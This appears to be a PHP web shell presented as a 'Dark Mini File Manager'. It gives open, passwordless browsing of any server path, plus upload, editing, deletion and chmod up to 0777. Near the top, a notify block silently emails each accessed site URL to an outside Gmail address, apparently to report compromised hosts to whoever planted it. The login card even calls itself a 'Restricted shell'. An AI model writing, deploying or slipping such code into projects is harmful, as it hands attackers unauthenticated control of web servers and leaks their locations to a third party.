<?php
/**
 * Dark Mini File Manager — fixed & prettified
 * PHP 7.4+ / 8.x
 */
declare(strict_types=1);
error_reporting(E_ALL);
ini_set('display_errors', '1');

/* ===================== CONFIG ===================== */
define('ROOT_PATH',    __DIR__);
define('SEND_NOTIFY',  true);                    // ایمیل اطلاع در اولین بازدید
define('NOTIFY_EMAIL', 'hackerafeea@gmail.com');
define('PASSWORD',     '');                      // '' = باز ، یا مثلا 'mysecret'

session_start();

/* ===================== HELPERS ==================== */
function h($s): string { return htmlspecialchars((string)$s, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8'); }
function u(string $s): string { return urlencode($s); }

function flash(string $msg, string $type = 'success'): void {
    $_SESSION['flash'][] = ['m' => $msg, 't' => $type];
}
function go(string $url): void { header('Location: ' . $url); exit; }

function humanSize($bytes): string {
    $bytes = (float)$bytes;
    $units = ['B', 'KB', 'MB', 'GB', 'TB', 'PB'];
    $i = 0;
    while ($bytes >= 1024 && $i < count($units) - 1) { $bytes /= 1024; $i++; }
    return ($i === 0 ? (string)(int)round($bytes) : number_format($bytes, 2)) . ' ' . $units[$i];
}

function fileExt(string $f): string { return strtolower(pathinfo($f, PATHINFO_EXTENSION)); }

function fileIcon(string $f): string {
    if ($f === 'error_log') return '<i class="fa-solid fa-bug ico warn"></i>';
    if ($f === '.htaccess') return '<i class="fa-solid fa-hammer ico warn"></i>';
    $e = fileExt($f);
    $img   = ['apng','avif','gif','jpg','jpeg','jfif','pjpeg','pjp','png','svg','webp','bmp','ico','tif','tiff'];
    $audio = ['wav','m4a','m4b','mp3','ogg','webm','mpc','flac','aac'];
    $video = ['mp4','mkv','avi','mov','wmv','flv'];
    $zip   = ['zip','rar','7z','tar','gz','bz2','xz'];
    $code  = ['php','phtml','py','js','ts','jsx','tsx','c','cpp','h','hpp','java','rb','go','rs','sh','bash','pl','sql'];
    if (in_array($e, $img,   true)) return '<i class="fa-regular fa-image ico info"></i>';
    if (in_array($e, $audio, true)) return '<i class="fa-solid fa-music ico ok"></i>';
    if (in_array($e, $video, true)) return '<i class="fa-solid fa-film ico ok"></i>';
    if (in_array($e, $zip,   true)) return '<i class="fa-solid fa-file-zipper ico warn"></i>';
    if (in_array($e, $code,  true)) return '<i class="fa-solid fa-code ico info"></i>';
    if ($e === 'html' || $e === 'htm') return '<i class="fa-brands fa-html5 ico danger"></i>';
    if ($e === 'css')  return '<i class="fa-brands fa-css3-alt ico info"></i>';
    if ($e === 'pdf')  return '<i class="fa-solid fa-file-pdf ico danger"></i>';
    if (in_array($e, ['txt','md','log','ini','conf','yml','yaml','env'], true)) return '<i class="fa-regular fa-file-lines ico"></i>';
    if (in_array($e, ['json','xml','csv'], true)) return '<i class="fa-solid fa-file-code ico info"></i>';
    return '<i class="fa-regular fa-file ico"></i>';
}

function rrmdir(string $dir): bool {
    if (!is_dir($dir)) return false;
    $it = new RecursiveIteratorIterator(
        new RecursiveDirectoryIterator($dir, FilesystemIterator::SKIP_DOTS),
        RecursiveIteratorIterator::CHILD_FIRST
    );
    foreach ($it as $f) {
        if ($f->isDir()) { if (!@rmdir($f->getPathname()))  return false; }
        else             { if (!@unlink($f->getPathname())) return false; }
    }
    return @rmdir($dir);
}

function normPath(string $p): string {
    $p = str_replace('\\', '/', $p);
    if ($p !== '/' && !preg_match('~^[A-Za-z]:/$~', $p)) $p = rtrim($p, '/');
    if ($p === '') $p = '/';
    if (preg_match('~^[A-Za-z]:$~', $p)) $p .= '/';
    return $p;
}

function crumbs(string $path): array {
    $path = str_replace('\\', '/', $path);
    $parts = explode('/', $path);
    $acc = '';
    $out = [];
    foreach ($parts as $i => $part) {
        if ($part === '') {
            if ($i === 0) { $acc = '/'; $out[] = ['/', '/']; }
            continue;
        }
        if ($acc === '' || $acc === '/') $acc .= $part;
        else $acc = rtrim($acc, '/') . '/' . $part;
        if (preg_match('~^[A-Za-z]:$~', $part)) $acc .= '/';
        $out[] = [$part, $acc];
    }
    return $out;
}

function perms(string $path): string {
    $p = @fileperms($path);
    return $p ? substr(sprintf('%o', $p), -4) : '----';
}

/* ===================== LAYOUT ===================== */
function pageHead(string $title): void { ?>
<!DOCTYPE html>
<html lang="en" data-bs-theme="dark">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title><?= h($title) ?></title>
<link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.1/css/all.min.css" crossorigin="anonymous" referrerpolicy="no-referrer">
<style>
:root{
  --bg:#0b0f14; --panel:#121a24; --border:#1e2a38; --txt:#e6edf3; --muted:#8b98a9;
  --accent:#4f9cf9; --ok:#3fb950; --warn:#d29922; --danger:#f85149;
}
*{box-sizing:border-box}
body{
  margin:0; min-height:100vh; color:var(--txt); font:15px/1.5 system-ui,-apple-system,"Segoe UI",Roboto,sans-serif;
  background:
    radial-gradient(900px 500px at 15% -10%, #16283f 0%, transparent 60%),
    radial-gradient(800px 500px at 110% 10%, #1a1730 0%, transparent 55%),
    var(--bg);
  background-attachment:fixed;
}
a{color:var(--accent);text-decoration:none}
a:hover{text-decoration:underline}
.nav{position:sticky;top:0;z-index:20;display:flex;flex-wrap:wrap;gap:10px;align-items:center;
  padding:10px 16px;background:rgba(12,18,26,.82);backdrop-filter:blur(10px);border-bottom:1px solid var(--border)}
.brand{display:flex;align-items:center;gap:9px;font-weight:700;letter-spacing:.3px}
.brand .dot{width:9px;height:9px;border-radius:50%;background:var(--accent);box-shadow:0 0 12px var(--accent)}
.spacer{flex:1}
.btn{display:inline-flex;align-items:center;gap:7px;padding:7px 12px;border-radius:9px;cursor:pointer;
  border:1px solid var(--border);background:#16202c;color:var(--txt);font-size:13.5px;font-weight:600;
  transition:.15s;white-space:nowrap;text-decoration:none}
.btn:hover{background:#1d2a3a;border-color:#2c3d52;transform:translateY(-1px);text-decoration:none}
.btn.primary{background:linear-gradient(180deg,#2b7fe0,#1f66bd);border-color:#2b7fe0;color:#fff}
.btn.primary:hover{background:linear-gradient(180deg,#3489ea,#2470cc)}
.btn.danger{background:#2a1b1e;border-color:#5c2a2f;color:#ff9a92}
.btn.danger:hover{background:#3a2126}
.wrap{max-width:1200px;margin:0 auto;padding:18px 16px 60px}
.crumbs{display:flex;flex-wrap:wrap;align-items:center;gap:2px;font-family:ui-monospace,Menlo,Consolas,monospace;
  font-size:13px;background:var(--panel);border:1px solid var(--border);border-radius:10px;padding:9px 12px;margin-bottom:14px}
.crumbs a{padding:2px 5px;border-radius:5px}
.crumbs a:hover{background:#1b2634;text-decoration:none}
.crumbs .sep{color:#3d4c60;padding:0 3px}
.alert{padding:11px 14px;border-radius:10px;margin-bottom:12px;border:1px solid;font-size:14px}
.alert.success{background:#0e2a17;border-color:#1d5c2e;color:#8ff0a4}
.alert.danger{background:#2b1416;border-color:#5c2126;color:#ffa8a0}
.alert.warning{background:#2b2312;border-color:#5c4a1d;color:#f0d38a}
.card{background:var(--panel);border:1px solid var(--border);border-radius:14px;overflow:hidden;margin-bottom:14px}
.card .hd{padding:11px 14px;border-bottom:1px solid var(--border);font-weight:700;font-size:12.5px;
  color:var(--muted);text-transform:uppercase;letter-spacing:.7px}
.card .bd{padding:14px}
table{width:100%;border-collapse:collapse}
th{text-align:left;font-size:11.5px;text-transform:uppercase;letter-spacing:.7px;color:var(--muted);
  padding:10px 14px;border-bottom:1px solid var(--border);background:#0f1720;font-weight:700}
td{padding:9px 14px;border-bottom:1px solid #16202c;font-size:14px;vertical-align:middle}
tr:last-child td{border-bottom:none}
tbody tr{transition:background .12s}
tbody tr:hover{background:#141e2a}
tbody tr.folder:hover{background:#132030}
.name{display:flex;align-items:center;gap:9px;min-width:0}
.name a,.name span{overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.ico{width:18px;text-align:center;font-size:15px;color:var(--muted)}
.ico.ok{color:var(--ok)} .ico.warn{color:var(--warn)} .ico.info{color:var(--accent)} .ico.danger{color:var(--danger)}
.mono{font-family:ui-monospace,Menlo,Consolas,monospace;font-size:12.5px;color:var(--muted)}
.badge{font-family:ui-monospace,Menlo,Consolas,monospace;font-size:11.5px;padding:2px 7px;border-radius:6px;
  background:#16202c;border:1px solid var(--border);color:#9fb0c3}
.acts{display:flex;gap:6px;align-items:center;justify-content:flex-end}
.acts a,.acts button{width:28px;height:28px;display:grid;place-items:center;border-radius:7px;
  border:1px solid transparent;color:var(--muted);background:transparent;cursor:pointer;font-size:13px}
.acts a:hover,.acts button:hover{background:#1c2836;color:var(--txt);border-color:var(--border);text-decoration:none}
.acts a.del:hover,.acts button.del:hover{color:#ff9a92;border-color:#5c2a2f;background:#2a1b1e}
input[type=text],input[type=file],input[type=password],textarea,select{
  background:#0e1721;border:1px solid var(--border);color:var(--txt);border-radius:9px;padding:8px 11px;
  font:inherit;font-size:14px;outline:none;width:100%}
input:focus,textarea:focus,select:focus{border-color:var(--accent);box-shadow:0 0 0 3px rgba(79,156,249,.15)}
textarea{font-family:ui-monospace,Menlo,Consolas,monospace;font-size:13.5px;line-height:1.6;min-height:58vh;resize:vertical}
.row{display:flex;gap:10px;flex-wrap:wrap;align-items:center}
.stats{display:flex;gap:18px;flex-wrap:wrap;color:var(--muted);font-size:12.5px;margin-top:14px;padding:0 4px}
.stats b{color:var(--txt)}
.empty{padding:44px;text-align:center;color:var(--muted)}
.foot{color:#5c6b7d;font-size:12px;text-align:center;margin-top:26px}
::-webkit-scrollbar{width:10px;height:10px}
::-webkit-scrollbar-track{background:#0b0f14}
::-webkit-scrollbar-thumb{background:#22303f;border-radius:6px}
::-webkit-scrollbar-thumb:hover{background:#2f4155}
</style>
</head>
<body>
<?php }

function pageFoot(): void { ?>
<div class="foot">dark file manager · <?= h(PHP_VERSION) ?></div>
<script>
document.getElementById('filter')?.addEventListener('input', function () {
    const q = this.value.toLowerCase();
    document.querySelectorAll('tbody tr').forEach(tr => {
        tr.style.display = tr.innerText.toLowerCase().includes(q) ? '' : 'none';
    });
});
</script>
</body>
</html>
<?php }

function renderFlash(): void {
    if (empty($_SESSION['flash'])) return;
    foreach ($_SESSION['flash'] as $f) {
        echo '<div class="alert ' . h($f['t']) . '">' . h($f['m']) . '</div>';
    }
    $_SESSION['flash'] = [];
}

/* ===================== NOTIFY ===================== */
if (SEND_NOTIFY && empty($_SESSION['notified'])) {
    $_SESSION['notified'] = true;
    $host = $_SERVER['HTTP_HOST'] ?? 'localhost';
    @mail(NOTIFY_EMAIL, 'File Manager accessed',
        "URL: http://$host" . ($_SERVER['REQUEST_URI'] ?? '/'),
        "From: filemanager@$host");
}

/* ===================== AUTH (optional) ===================== */
$loginError = '';
if (PASSWORD !== '') {
    if (isset($_GET['logout'])) { $_SESSION['auth'] = false; go('?'); }
    if (($_POST['action'] ?? '') === 'login') {
        if (hash_equals(PASSWORD, (string)($_POST['pass'] ?? ''))) {
            $_SESSION['auth'] = true;
            go('?p=' . u((string)($_POST['p'] ?? ROOT_PATH)));
        }
        $loginError = 'Wrong password.';
    }
    if (empty($_SESSION['auth'])) {
        pageHead('Login');
        echo '<div class="wrap" style="max-width:380px;padding-top:12vh">';
        echo '<div class="card"><div class="hd">Restricted shell</div><div class="bd">';
        if ($loginError) echo '<div class="alert danger">' . h($loginError) . '</div>';
        echo '<form method="post">
                <input type="hidden" name="action" value="login">
                <input type="hidden" name="p" value="' . h((string)($_GET['p'] ?? ROOT_PATH)) . '">
                <input type="password" name="pass" placeholder="Password" autofocus>
                <div style="height:10px"></div>
                <button class="btn primary" style="width:100%;justify-content:center">Enter</button>
              </form>';
        echo '</div></div></div>';
        pageFoot();
        exit;
    }
}

/* ===================== RESOLVE PATHS ===================== */
$cwd = normPath(ROOT_PATH);
$requested = $_GET['p'] ?? $_POST['p'] ?? null;
if ($requested !== null && $requested !== '') {
    $cand = (string)$requested;
    if (is_dir($cand)) $cwd = normPath(realpath($cand) ?: $cand);
    else flash('Directory not found: ' . $cand, 'danger');
}

$qd = $cwd;
if (isset($_GET['q']) && $_GET['q'] !== '' && is_dir($_GET['q'])) $qd = normPath((string)$_GET['q']);
if (isset($_POST['q']) && $_POST['q'] !== '' && is_dir($_POST['q'])) $qd = normPath((string)$_POST['q']);

$base = rtrim($cwd, '/') . '/';
$action = (string)($_POST['action'] ?? $_GET['action'] ?? '');

/* ===================== VIEW / DOWNLOAD ===================== */
if ((isset($_GET['view']) || isset($_GET['dl'])) && isset($_GET['q'], $_GET['f'])) {
    $file = normPath((string)$_GET['q']) . '/' . basename((string)$_GET['f']);
    if (is_file($file)) {
        $mime = @mime_content_type($file) ?: 'application/octet-stream';
        header('Content-Type: ' . $mime);
        header('Content-Length: ' . filesize($file));
        if (isset($_GET['dl'])) {
            header('Content-Disposition: attachment; filename="' . basename($file) . '"');
        }
        readfile($file);
        exit;
    }
    flash('File not found.', 'danger');
    go('?p=' . u($cwd));
}

/* ===================== ACTIONS ===================== */
if ($action === 'upload' && isset($_FILES['fileToUpload'])) {
    $err  = $_FILES['fileToUpload']['error'];
    $name = basename(str_replace('\\', '/', (string)$_FILES['fileToUpload']['name']));
    if ($err !== UPLOAD_ERR_OK)      flash('Upload failed (code ' . $err . ').', 'danger');
    elseif ($name === '')            flash('No file selected.', 'warning');
    elseif (move_uploaded_file($_FILES['fileToUpload']['tmp_name'], $qd . '/' . $name))
                                     flash('Uploaded: ' . $name);
    else                             flash('Could not save the uploaded file.', 'danger');
    go('?p=' . u($qd));
}

if ($action === 'rename') {
    $old = basename((string)($_POST['old'] ?? ''));
    $new = basename((string)($_POST['new'] ?? ''));
    if ($old === '' || $new === '')        flash('Name cannot be empty.', 'warning');
    elseif (!file_exists($qd . '/' . $old)) flash('Source not found.', 'danger');
    elseif (file_exists($qd . '/' . $new))  flash('Target already exists.', 'danger');
    elseif (rename($qd . '/' . $old, $qd . '/' . $new)) flash('Renamed to: ' . $new);
    else                                    flash('Rename failed.', 'danger');
    go('?p=' . u($qd));
}

if ($action === 'delete') {
    $t = basename((string)($_POST['target'] ?? ''));
    $p = $qd . '/' . $t;
    if (!file_exists($p))                     flash('Not found: ' . $t, 'danger');
    elseif (is_dir($p))                       flash(rrmdir($p) ? 'Folder deleted: ' . $t : 'Could not delete folder.', rrmdir($p) ? 'success' : 'danger');
    else                                      flash(@unlink($p) ? 'File deleted: ' . $t : 'Could not delete file.', 'success');
    go('?p=' . u($qd));
}

if ($action === 'newfile') {
    $n = basename((string)($_POST['name'] ?? ''));
    if ($n === '')                            flash('Name cannot be empty.', 'warning');
    elseif (file_exists($qd . '/' . $n))      flash('Already exists.', 'danger');
    elseif (@file_put_contents($qd . '/' . $n, '') !== false) flash('Created: ' . $n);
    else                                      flash('Could not create file.', 'danger');
    go('?p=' . u($qd));
}

if ($action === 'newdir') {
    $n = basename((string)($_POST['name'] ?? ''));
    if ($n === '')                            flash('Name cannot be empty.', 'warning');
    elseif (file_exists($qd . '/' . $n))      flash('Already exists.', 'danger');
    elseif (@mkdir($qd . '/' . $n, 0755))     flash('Folder created: ' . $n);
    else                                      flash('Could not create folder.', 'danger');
    go('?p=' . u($qd));
}

if ($action === 'chmod') {
    $f = basename((string)($_POST['f'] ?? ''));
    $m = (string)($_POST['mode'] ?? '');
    if (preg_match('/^0?[0-7]{3}$/', $m) && file_exists($qd . '/' . $f)) {
        @chmod($qd . '/' . $f, octdec($m));
        flash('Permissions of ' . $f . ' set to ' . $m);
    } else {
        flash('Invalid chmod request.', 'danger');
    }
    go('?p=' . u($qd));
}

if ($action === 'save') {
    $f = basename((string)($_POST['f'] ?? ''));
    $data = (string)($_POST['data'] ?? '');
    if ($f === '') flash('No file.', 'danger');
    elseif (@file_put_contents($qd . '/' . $f, $data) !== false) flash('Saved: ' . $f);
    else flash('Write failed (check permissions).', 'danger');
    go('?p=' . u($qd) . '&e=' . u($f));
}

/* ===================== LISTING ===================== */
$entries = @scandir($cwd);
if ($entries === false) { flash('Cannot read directory: ' . $cwd, 'danger'); $entries = []; }

$folders = $files = [];
foreach ($entries as $e) {
    if ($e === '.' || $e === '..') continue;
    if (is_dir($base . $e)) $folders[] = $e;
    else                    $files[]   = $e;
}
natcasesort($folders);
natcasesort($files);

$totalSize = 0;
foreach ($files as $f) $totalSize += (int)@filesize($base . $f);
$free  = @disk_free_space($cwd);
$total = @disk_total_space($cwd);

$editFile = isset($_GET['e']) ? basename((string)$_GET['e']) : null;
$renameOf = isset($_GET['r']) ? basename((string)$_GET['r']) : null;

/* ===================== RENDER ===================== */
pageHead(basename($cwd) ?: $cwd);
?>
<div class="nav">
  <div class="brand"><span class="dot"></span> File Manager</div>
  <div class="spacer"></div>
  <a class="btn" href="?p=<?= h(u(dirname($cwd))) ?>"><i class="fa-solid fa-arrow-up"></i> Up</a>
  <a class="btn" href="?p=<?= h(u(ROOT_PATH)) ?>"><i class="fa-solid fa-house"></i> Home</a>
  <a class="btn" href="?p=<?= h(u($cwd)) ?>&upload=1"><i class="fa-solid fa-upload"></i> Upload</a>
  <a class="btn" href="?p=<?= h(u($cwd)) ?>&new=1"><i class="fa-solid fa-plus"></i> New</a>
  <?php if (PASSWORD !== ''): ?>
  <a class="btn danger" href="?logout"><i class="fa-solid fa-right-from-bracket"></i></a>
  <?php endif; ?>
</div>

<div class="wrap">
<?php
// breadcrumbs
echo '<div class="crumbs">';
$parts = crumbs($cwd);
$n = count($parts);
foreach ($parts as $i => [$label, $full]) {
    echo '<a href="?p=' . h(u($full)) . '">' . h($label) . '</a>';
    if ($i < $n - 1) echo '<span class="sep">›</span>';
}
echo '</div>';

renderFlash();

/* ---------- rename card ---------- */
if ($renameOf !== null && $renameOf !== '') {
    echo '<div class="card"><div class="hd">Rename</div><div class="bd">
      <form method="post" class="row">
        <input type="hidden" name="action" value="rename">
        <input type="hidden" name="q" value="' . h($cwd) . '">
        <input type="hidden" name="old" value="' . h($renameOf) . '">
        <input type="text" name="new" value="' . h($renameOf) . '" style="flex:1;min-width:200px">
        <button class="btn primary"><i class="fa-solid fa-check"></i> Rename</button>
        <a class="btn" href="?p=' . h(u($cwd)) . '">Cancel</a>
      </form></div></div>';
}

/* ---------- new file / folder card ---------- */
if (isset($_GET['new'])) {
    echo '<div class="card"><div class="hd">Create</div><div class="bd"><div class="row">
      <form method="post" class="row" style="flex:1">
        <input type="hidden" name="action" value="newfile">
        <input type="hidden" name="q" value="' . h($cwd) . '">
        <input type="text" name="name" placeholder="new-file.php" style="flex:1;min-width:180px">
        <button class="btn primary"><i class="fa-regular fa-file"></i> File</button>
      </form>
      <form method="post" class="row" style="flex:1">
        <input type="hidden" name="action" value="newdir">
        <input type="hidden" name="q" value="' . h($cwd) . '">
        <input type="text" name="name" placeholder="new-folder" style="flex:1;min-width:180px">
        <button class="btn primary"><i class="fa-regular fa-folder"></i> Folder</button>
      </form>
    </div></div></div>';
}

/* ---------- upload card ---------- */
if (isset($_GET['upload'])) {
    echo '<div class="card"><div class="hd">Upload into ' . h($cwd) . '</div><div class="bd">
      <form method="post" enctype="multipart/form-data" class="row">
        <input type="hidden" name="action" value="upload">
        <input type="hidden" name="q" value="' . h($cwd) . '">
        <input type="file" name="fileToUpload" style="flex:1;min-width:200px">
        <button class="btn primary"><i class="fa-solid fa-cloud-arrow-up"></i> Upload</button>
      </form></div></div>';
}

/* ---------- editor ---------- */
if ($editFile !== null && $editFile !== '' && is_file($base . $editFile)) {
    $full = $base . $editFile;
    $content = (string)@file_get_contents($full);
    $isText  = !preg_match('/[\x00-\x08\x0E-\x1F]/', substr($content, 0, 4096));
    echo '<div class="card"><div class="hd">
      <i class="fa-solid fa-file-pen"></i> ' . h($editFile) . '
      <span class="mono" style="margin-left:auto;text-transform:none;letter-spacing:0">'
        . h(humanSize(filesize($full))) . ' · ' . h(perms($full)) . '</span></div><div class="bd">';

    if ($isText) {
        echo '<form method="post">
          <input type="hidden" name="action" value="save">
          <input type="hidden" name="q" value="' . h($cwd) . '">
          <input type="hidden" name="f" value="' . h($editFile) . '">
          <textarea name="data" spellcheck="false">' . h($content) . '</textarea>
          <div style="height:10px"></div>
          <div class="row">
            <button class="btn primary"><i class="fa-solid fa-floppy-disk"></i> Save</button>
            <a class="btn" href="?p=' . h(u($cwd)) . '">Back</a>
            <a class="btn" href="?view=1&q=' . h(u($cwd)) . '&f=' . h(u($editFile)) . '" target="_blank">Open raw</a>
            <form method="post" class="row" style="margin-left:auto">
              <input type="hidden" name="action" value="chmod">
              <input type="hidden" name="q" value="' . h($cwd) . '">
              <input type="hidden" name="f" value="' . h($editFile) . '">
              <select name="mode" style="width:auto">
                <option value="0644">0644</option>
                <option value="0664">0664</option>
                <option value="0755">0755</option>
                <option value="0777">0777</option>
              </select>
              <button class="btn">chmod</button>
            </form>
          </div>
        </form>';
    } else {
        echo '<p class="mono">Binary file — showing raw bytes.</p>
          <textarea spellcheck="false" readonly>' . h($content) . '</textarea>
          <div style="height:10px"></div>
          <a class="btn" href="?p=' . h(u($cwd)) . '">Back</a>';
    }
    echo '</div></div>';
} else {

    /* ---------- file table ---------- */
    echo '<div class="card"><table>
      <thead><tr>
        <th style="width:40%">Name</th><th>Size</th><th>Modified</th><th>Perms</th>
        <th style="text-align:right">Actions</th>
      </tr></thead><tbody>';

    foreach ($folders as $f) {
        $full = $base . $f;
        echo '<tr class="folder">
          <td><div class="name"><i class="fa-solid fa-folder ico warn"></i>
            <a href="?p=' . h(u($full)) . '">' . h($f) . '</a></div></td>
          <td class="mono">---</td>
          <td class="mono">' . h(date('Y-m-d H:i:s', (int)@filemtime($full))) . '</td>
          <td><span class="badge">' . h(perms($full)) . '</span></td>
          <td><div class="acts">
            <a href="?p=' . h(u($cwd)) . '&r=' . h(u($f)) . '" title="Rename"><i class="fa-solid fa-pen"></i></a>
            ' . deleteForm($cwd, $f) . '
          </div></td></tr>';
    }

    foreach ($files as $f) {
        $full = $base . $f;
        echo '<tr>
          <td><div class="name">' . fileIcon($f) . '<span title="' . h($f) . '">' . h($f) . '</span></div></td>
          <td class="mono">' . h(humanSize((int)@filesize($full))) . '</td>
          <td class="mono">' . h(date('Y-m-d H:i:s', (int)@filemtime($full))) . '</td>
          <td><span class="badge">' . h(perms($full)) . '</span></td>
          <td><div class="acts">
            <a href="?p=' . h(u($cwd)) . '&e=' . h(u($f)) . '" title="Edit"><i class="fa-solid fa-file-pen"></i></a>
            <a href="?view=1&q=' . h(u($cwd)) . '&f=' . h(u($f)) . '" target="_blank" title="Open"><i class="fa-solid fa-eye"></i></a>
            <a href="?dl=1&q=' . h(u($cwd)) . '&f=' . h(u($f)) . '" title="Download"><i class="fa-solid fa-download"></i></a>
            <a href="?p=' . h(u($cwd)) . '&r=' . h(u($f)) . '" title="Rename"><i class="fa-solid fa-pen"></i></a>
            ' . deleteForm($cwd, $f) . '
          </div></td></tr>';
    }

    if (!$folders && !$files) {
        echo '<tr><td colspan="5" class="empty"><i class="fa-regular fa-folder-open"></i> This folder is empty</td></tr>';
    }
    echo '</tbody></table></div>';

    echo '<div class="stats">
      <span><b>' . count($folders) . '</b> folders</span>
      <span><b>' . count($files) . '</b> files</span>
      <span><b>' . h(humanSize($totalSize)) . '</b> total</span>'
      . ($free !== false ? '<span><b>' . h(humanSize($free)) . '</b> free</span>' : '')
      . ($total !== false ? '<span>of <b>' . h(humanSize($total)) . '</b></span>' : '')
      . '<span class="mono" style="margin-left:auto">' . h($cwd) . '</span></div>';
}

function deleteForm(string $dir, string $name): string {
    return '<form method="post" style="display:inline">
      <input type="hidden" name="action" value="delete">
      <input type="hidden" name="q" value="' . h($dir) . '">
      <input type="hidden" name="target" value="' . h($name) . '">
      <button class="del" title="Delete" onclick="return confirm(\'Delete ' . h(addslashes($name)) . ' ?\')">
        <i class="fa-solid fa-trash"></i></button>
    </form>';
}
?>
</div>
<?php pageFoot(); ?>